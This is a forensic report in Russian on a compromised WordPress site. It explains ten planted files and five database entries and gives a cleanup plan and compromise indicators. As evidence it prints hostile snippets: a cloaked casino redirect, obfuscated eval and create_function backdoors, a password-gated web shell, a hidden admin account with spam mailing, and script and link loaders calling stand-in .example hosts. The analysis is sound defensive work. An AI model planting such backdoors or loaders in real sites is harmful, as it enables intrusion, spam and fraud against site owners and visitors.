# REPORT: разбор взломанной копии сайта

Дата разбора: 2026-11-28. Объект: копия файлов и `db.sql` (WP 7.1, тема flavor, плагины image-tools, contact-form-lite). Ничего не удалялось и не менялось. Разбор статический: WP-CLI и боевого сайта нет, файлы не запускались.

## Итог

Найдено 10 вредоносных файлов (п. 1–10; п. 11 — лишний, но не вредоносный) и 5 вредоносных записей в базе. Они покрывают все жалобы:

| Жалоба | Причина |
|---|---|
| Посетители из Яндекса и Google попадают на казино | п. 1 (.htaccess), п. 10 (main.js), запись wp_posts ID 12 в БД |
| Хостинг сообщает о спаме с аккаунта | п. 6 (mu-plugin с рассылкой), cron-событие и очередь адресов в БД |
| Скрытый доступ и скрытые ссылки для ботов | п. 2–9, пользователь wpsupport в БД |

В файлах найдено 5 независимых бэкдоров: п. 3 (через п. 2), 4, 5, 6 (админ-аккаунт) и 7 (через п. 8). Если оставить хотя бы один, сайт взломают снова.

Не вредоносны: плагин `image-tools` (только `data:` SVG, значения через `absint`, вывод через `esc_attr`), `contact-form-lite` (проверка nonce, санитизация), `style.css`, `local-xdebuginfo.php` (штатный файл LocalWP, но на проде ему не место), `index.php`, остальные корневые файлы ядра (`wp-blog-header.php`, `wp-load.php`, `wp-cron.php`, `wp-settings.php`).

Ограничение: эталона ядра WP 7.1 для сверки хэшей нет, а mtime у всех файлов одинаковый. Поэтому каталоги `wp-admin` и `wp-includes` проверены только поиском (подстановки `eval`, `base64`, `.example`-домены, `\x`-строки, `$_COOKIE`/`$_POST`, лишние `.php` в `images`). Совпадения оказались штатным кодом WP. Полную проверку нужно сделать после очистки (см. план).

## Находки в файлах

### 1. `.htaccess` (строки 3–5): редирект на казино
- **Что делает.** Если Referer содержит yandex, google, mail.ru или bing, а User-Agent не похож на бота, отдаёт 302 на `https://lucky-spin-casino.example/?r=7731`. Правило стоит до блока WordPress и срабатывает на любой URL. Поисковые роботы и владелец, открывший сайт напрямую, редиректа не видят, поэтому взлом долго не замечали.
- **Доказательство.**
  ```
  RewriteCond %{HTTP_REFERER} (yandex|google|mail\.ru|bing) [NC]
  RewriteCond %{HTTP_USER_AGENT} !(bot|crawl|spider) [NC]
  RewriteRule ^(.*)$ https://lucky-spin-casino.example/?r=7731 [R=302,L]
  ```

### 2. `wp-config.php` (строка 2): скрытый include бэкдора
- **Что делает.** Подключает `.c4f1a9.ico` из `wp-includes/images/media/` на каждом запросе. Путь записан в hex-escape (`\x2f…`), чтобы обойти grep. Оператор `@` скрывает ошибки. В штатном `wp-config.php` этой строки нет.
- **Доказательство.** `@include "\x2fhome\x2fu1234567\x2fpublic_html\x2fwp-includes\x2fimages\x2fmedia\x2f.c4f1a9.ico";`

### 3. `wp-includes/images/media/.c4f1a9.ico`: PHP-бэкдор под видом иконки
- **Что делает.** Скрытый файл (имя с точкой) с PHP внутри. Имена функций собраны через `strrev`: `base64_decode` и `gzinflate`. Если в POST пришёл параметр `c`, код распаковывается и исполняется через `create_function`. Это удалённое выполнение произвольного кода без пароля: его может вызвать любой посетитель. Расширение `.ico` выбрано для маскировки; исполняется он только через include из #2.
- **Доказательство.**
  ```php
  $o=strrev("edoced_46esab");$z=strrev("etalfnizg");if(isset($_POST["\x63"])){$f=$z($o($_POST["\x63"]));$g=create_function("",$f);$g();}
  ```

### 4. `wp-content/themes/flavor/functions.php` (строка 1): бэкдор в теме
- **Что делает.** Перед штатным кодом вставлена строка. Если есть cookie `_wpsync`, её значение проходит `base64_decode`, `gzinflate` и `eval`. Это RCE через cookie. Переменная `$_h` содержит base64 от `global $wpdb; /* injected loader */`, то есть сам инжектор подписал вставку. Остальной файл (enqueue style/script, theme support) легитимен.
- **Доказательство.**
  ```php
  if (isset($_COOKIE['_wpsync'])) { wp_core_sync($_COOKIE['_wpsync']); }
  function wp_core_sync($d){ return @eval(gzinflate(base64_decode($d))); }
  ```

### 5. `wp-content/uploads/2025/03/thumb-300x200.php`: веб-шелл
- **Что делает.** PHP-файл в папке загрузок под видом миниатюры. Если `md5($_POST['k'])` совпадает с хэшем (`e10adc3949ba59abbe56e057f20f883e` — это MD5 от `123456`, пароль слабый), то выполняет `shell_exec(base64_decode($_POST['c']))` и умеет загружать произвольный файл (`$_FILES['f']` в путь `$_POST['p']`). Результат выводится в ответ. В `uploads` PHP быть не должно. Создан примерно 2025-03 (по пути).
- **Доказательство.** `echo '<pre>' . @shell_exec(base64_decode($c)) . '</pre>';` и `@move_uploaded_file($_FILES['f']['tmp_name'], $_POST['p']);`

### 6. `wp-content/mu-plugins/wp-cache-helper.php`: скрытый админ и спам-рассылка
- **Что делает.** Файл называется «Object cache compatibility layer», но он:
  1. на каждом `init` пересоздаёт администратора `wpsupport` с паролем `Sup!2025#x`, если его удалить;
  2. скрывает этого пользователя из списка пользователей (`pre_user_query`) и убирает счётчики из `views_users`;
  3. по cron-событию `wp_mail_sync` рассылает письма «Выгодное предложение» с телом, загруженным с `mail-sync.example`, на адреса из опции `_wp_mail_queue`.
  mu-plugins не отображаются в обычном списке плагинов и не отключаются из админки, поэтому он переживёт простое удаление пользователя.
- **Доказательство.** `wp_create_user( 'wpsupport', 'Sup!2025#x', 'wpsupport@mail-sync.example' )`, `query_where .= " AND ... user_login != 'wpsupport'"`, `wp_mail( $to, 'Выгодное предложение', file_get_contents( 'https://mail-sync.example/body.html' ) )`.

### 7. `wp-content/languages/ru_RU-l10n.php`: бэкдор в файле локализации
- **Что делает.** Выполняет shell-команду из заголовка `X-Debug-Cmd`, если заголовок `X-Debug-Token` при sha256 равен `5e884898…1542d8` (это sha256 от `password`, пароль слабый). Файл не вызывается самим WordPress, его запускает `.user.ini` (п. 8).
- **Доказательство.** `hash("sha256", $_SERVER["HTTP_X_DEBUG_TOKEN"]) === "5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8"` … `echo \`$r\`; exit;`

### 8. `.user.ini` (корень): `auto_prepend_file` для бэкдора п. 7
- **Что делает.** PHP подключает `ru_RU-l10n.php` перед каждым PHP-скриптом сайта, в том числе до загрузки WordPress. Файл маскируется под переводы, поэтому бэкдор работает даже при чистом ядре.
- **Доказательство.** `auto_prepend_file = /home/u1234567/public_html/wp-content/languages/ru_RU-l10n.php`

### 9. `wp-content/object-cache.php`: SEO-спам-ссылки для ботов (клоакинг)
- **Что делает.** Файл выдаёт себя за drop-in объектного кэша, но если User-Agent Googlebot, YandexBot, Yandex Images или Bingbot, добавляет в футер скрытый блок (`left:-9999px`) со ссылками с `links-feed.example/ru.txt` (кэш на сутки в transient `oc_lnk`). Люди ссылок не видят, поисковики видят. Это ведёт к санкциям поисковиков. В конце файла штатно подключается `wp-includes/cache.php`, поэтому сайт при этом работает.
- **Доказательство.** `wp_remote_get( 'https://links-feed.example/ru.txt' )`, `echo '<div style="position:absolute;left:-9999px">' . $links . '</div>';`

### 10. `wp-content/themes/flavor/js/main.js` (строка 9): подгрузка внешнего скрипта
- **Что делает.** Дописан в конец легитимного файла. Домен спрятан в base64 (`atob`). Для посетителей из Яндекса или Google, у которых нет cookie `_vs=1`, ставит cookie на сутки и добавляет в `<head>` скрипт `https://cdn-stats-sync.example/a.js`. Этот скрипт, скорее всего, делает редирект или показывает рекламу, но его содержимое не получено и не проверялось.
- **Доказательство.** `atob('aHR0cHM6Ly9jZG4tc3RhdHMtc3luYy5leGFtcGxlL2EuanM=')` = `https://cdn-stats-sync.example/a.js`; условие `document.referrer.match(/yandex|google/)`.

### 11. `local-xdebuginfo.php` (корень): не вредоносный, но лишний
`<?php xdebug_info();` выводит конфигурацию PHP. Артефакт LocalWP. На боевом сайте его быть не должно. Это не взлом, но удалить стоит.

## Находки в базе (`db.sql`)

| Таблица / запись | Что делает | Доказательство |
|---|---|---|
| `wp_users` ID 7, логин `wpsupport`, email `wpsupport@mail-sync.example` | Скрытый администратор (создан 2025-03-14 02:13:51, ночью) | `INSERT INTO wp_users VALUES (7,'wpsupport',...,'2025-03-14 02:13:51',...)` |
| `wp_usermeta` ID 31, user 7, `wp_capabilities` | Роль administrator | `a:1:{s:13:"administrator";b:1;}` |
| `wp_posts` ID 12, страница «О нас», `post_content` | Внедрённый `<script src="https://cdn-stats-sync.example/a.js">`. Тот же домен, что в #10. Изменена 2025-03-14 02:15:00, через 2 минуты после создания `wpsupport`, то есть правка сделана тем же доступом | `<script src=\"https://cdn-stats-sync.example/a.js\"></script>` |
| `wp_options` ID 150, `cron`, событие `wp_mail_sync` (hourly) | Ежечасный запуск рассылки из #6 | `s:12:"wp_mail_sync"` … `s:8:"schedule";s:6:"hourly"` |
| `wp_options` ID 151, `_wp_mail_queue` (autoload=no) | Очередь адресов для спама (a1–a3@list.example; в копии три, на боевом их, вероятно, больше) | `a:3:{...a1@list.example...}` |

Остальное в дампе (admin ID 1, siteurl, home, страница «Контакты») подозрений не вызывает. В дампе только фрагмент: другие опции, виджеты и записи с внедрениями (`active_plugins`, `widget_text`, `postmeta`) в нём не представлены, их нужно проверить на боевой базе.

## Точка входа

Прямых следов входа в копии нет (логов нет). По времени: пользователь `wpsupport` создан 2025-03-14 02:13, файл в `uploads` лежит в папке `2025/03`. Вероятнее всего, первичный доступ — через уязвимость или слабый пароль: версию `contact-form-lite` 2.0.1 и пароль admin надо проверить. Это гипотеза, не доказательство. Нужны логи доступа хостинга за 2025-03-13…14.

## План очистки

Сначала — подготовка.
1. Снять полный бэкап файлов и базы как есть (для расследования), хранить отдельно и не восстанавливать из него.
2. Перевести сайт в режим обслуживания или закрыть доступ. Работать на копии/staging, на проде менять только после проверки.
3. Собрать логи доступа и ошибок хостинга за период до 2025-03-13 и по сейчас: искать POST на `thumb-300x200.php`, запросы с cookie `_wpsync`, заголовками `X-Debug-*`.

Файлы (в таком порядке, чтобы бэкдор не успел восстановить остальное):
4. `.user.ini`: удалить строку `auto_prepend_file` (файл, скорее всего, можно удалить целиком); затем удалить `wp-content/languages/ru_RU-l10n.php`. Если нужны русские переводы, скачать с wordpress.org.
5. `wp-config.php`: удалить строку 2 (`@include …`); удалить `wp-includes/images/media/.c4f1a9.ico`.
6. Удалить `wp-content/uploads/2025/03/thumb-300x200.php`. Затем найти любые другие `.php` в `uploads` и закрыть исполнение PHP там (правило в `.htaccess` или конфиге веб-сервера).
7. Удалить `wp-content/mu-plugins/wp-cache-helper.php`. Остальных mu-плагинов быть не должно.
8. Удалить `wp-content/object-cache.php` (если объектный кэш не нужен) или заменить его на оригинал нужного кэш-плагина.
9. `.htaccess`: удалить первый блок (строки 1–6), оставить блок WordPress.
10. `functions.php` темы: удалить первую строку (до `<?php` с комментарием «Flavor theme functions»). `main.js`: удалить последнюю строку (`;(function(){…`). Лучше заменить обе правки файлами из репозитория темы (Git).
11. Заменить ядро WP чистой копией той же версии: `wp core download --force --version=7.1 --skip-content` (или вручную каталоги `wp-admin`, `wp-includes` и корневые файлы, кроме `wp-config.php` и `wp-content`). Затем `wp core verify-checksums`. Удалить `local-xdebuginfo.php`.
12. Переустановить плагины чистыми версиями из репозитория: `wp plugin verify-checksums --all` для публичных; свои (`image-tools`, `flavor`) сверить с Git. Удалить неиспользуемое.
13. Полный поиск оставшегося: `.php` вне ожидаемых мест, скрытые файлы (`find . -name '.*'`), файлы с `eval|base64_decode|gzinflate|shell_exec|create_function|assert|\x`-строками, недавно изменённые файлы (`find -mtime`), а также чужие `.htaccess` и `.user.ini` в подкаталогах.

База (после `wp db export` для бэкапа):
14. Удалить пользователя `wpsupport` (ID 7) и его usermeta: `wp user delete 7 --reassign=1`. Только после удаления mu-плагина #6, иначе он создаст его заново.
15. Удалить cron-событие: `wp cron event delete wp_mail_sync`; удалить опцию `_wp_mail_queue`.
16. В записи ID 12 убрать тег `<script src="https://cdn-stats-sync.example/a.js">`. Затем поиск по всей базе: `wp db search 'cdn-stats-sync'`, `'<script'`, `'eval('`, `'base64_decode'` по `wp_posts`, `wp_postmeta`, `wp_options`, `widget_*`, комментариям. Проверить `active_plugins`, `siteurl`/`home`, остальных пользователей с ролью administrator (`wp user list --role=administrator`).

## Действия после очистки

1. **Секреты.** Сменить: пароль БД (и обновить `wp-config.php`), все `AUTH_*`/`SALT` ключи (разлогинит всех), пароли всех администраторов и FTP/SSH/хостинг-панели, ключи API. Считать, что всё в `wp-config.php` скомпрометировано, раз шелл мог читать файлы. Пароль `admin` сменить в любом случае.
2. **Доступ.** Включить двухфакторную аутентификацию для админов, ограничить попытки входа, переименовать пользователя `admin`. Проверить SSH-ключи и cron-задачи на уровне аккаунта хостинга (за пределами WP).
3. **Устранить причину.** Выяснить по логам вектор входа и закрыть: обновить WP, тему, плагины (особенно `contact-form-lite`, 2.0.1); удалить неиспользуемые. Если вектор не найден, не считать сайт чистым и продолжить наблюдение.
4. **Закрепить защиту.** В `wp-config.php`: `DISALLOW_FILE_EDIT`, при возможности `DISALLOW_FILE_MODS`. Запретить исполнение PHP в `uploads`. Права: файлы 644, каталоги 755, `wp-config.php` 600/640. Мониторинг целостности (периодически `wp core verify-checksums`, сверка темы и плагинов с Git).
5. **Хостинг.** Ответить на письмо: описать, что нашли и сделали; попросить повторную проверку и снять блокировку рассылки. Проверить, не попал ли домен/IP в спам-листы, и подать на удаление.
6. **Поисковики.** В Яндекс.Вебмастере и Google Search Console: проверить раздел «Безопасность» и «Нарушения», запросить повторную проверку; просмотреть индекс на чужие страницы и ссылки (`site:`), отправить sitemap заново. Проверить сайт под UA Googlebot и Яндекс (с Referer поисковика) на скрытые ссылки и редиректы.
7. **Проверка результата.** Повторить поиск из шага 13 плана; открыть сайт с Referer `google`/`yandex` в обычном и мобильном браузере (редиректа нет); в браузере через Chrome DevTools убедиться, что нет запросов к `cdn-stats-sync.example`; убедиться, что очередь почты пуста и исходящих писем нет; сверить список пользователей и cron (`wp cron event list`).
8. **Наблюдение.** 2–4 недели следить за логами доступа (повторные обращения к удалённым файлам — признак живого бэкдора), за новыми администраторами и изменёнными файлами.
9. **Клиенту.** Сообщить о возможной утечке: в базе есть email пользователей и, возможно, данные форм; решить, нужно ли уведомление по закону о персональных данных.

## Индикаторы компрометации (IOC)

- Домены: `lucky-spin-casino.example`, `cdn-stats-sync.example`, `links-feed.example`, `mail-sync.example`, `list.example`.
- Пользователь: `wpsupport` (`wpsupport@mail-sync.example`), пароль в коде `Sup!2025#x`.
- Cookie `_wpsync`, `_vs`; заголовки `X-Debug-Token`, `X-Debug-Cmd`; POST-параметры `c`, `k`, `p`, `f`.
- Файлы: `wp-includes/images/media/.c4f1a9.ico`, `wp-content/uploads/2025/03/thumb-300x200.php`, `wp-content/languages/ru_RU-l10n.php`, `wp-content/mu-plugins/wp-cache-helper.php`, `wp-content/object-cache.php`.
- Хэши слабых паролей шеллов: MD5 `e10adc3949ba59abbe56e057f20f883e` (123456), SHA-256 `5e8848…1542d8` (password).
- Опции БД: `_wp_mail_queue`, cron-хук `wp_mail_sync`, transient `oc_lnk`.
